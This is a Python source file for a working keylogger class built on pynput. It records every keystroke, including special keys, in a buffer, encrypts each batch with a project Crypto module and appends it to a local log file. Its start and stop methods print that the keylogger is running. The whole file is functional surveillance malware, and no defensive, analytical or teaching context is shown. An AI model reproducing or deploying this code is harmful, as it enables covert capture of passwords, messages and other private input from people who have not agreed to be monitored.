from pynput import keyboard
import threading
import time
from src.crypto import Crypto

class KeyLogger:
    def __init__(self, log_file="logs.txt"):
        self.log_file = log_file
        self.crypto = Crypto()
        self.buffer = []
        self.is_running = False
        self.listener = None

    def _on_press(self, key):
        try:
            self.buffer.append(key.char)
        except AttributeError:
            # Special keys (Shift, Enter, etc.)
            special = str(key).replace("Key.", "")
            self.buffer.append(f"[{special}]")
        
        # Flush buffer every 50 keystrokes
        if len(self.buffer) >= 50:
            self._flush_buffer()

    def _flush_buffer(self):
        if not self.buffer:
            return
        data = "".join(self.buffer) + "\n"
        encrypted = self.crypto.encrypt(data)
        with open(self.log_file, "a") as f:
            f.write(encrypted + "\n")
        self.buffer.clear()

    def start(self):
        self.is_running = True
        self.listener = keyboard.Listener(on_press=self._on_press)
        self.listener.start()
        print("[*] Keylogger started. Press Ctrl+C to stop.")

    def stop(self):
        self.is_running = False
        if self.listener:
            self.listener.stop()
        self._flush_buffer()
        print("[*] Keylogger stopped.")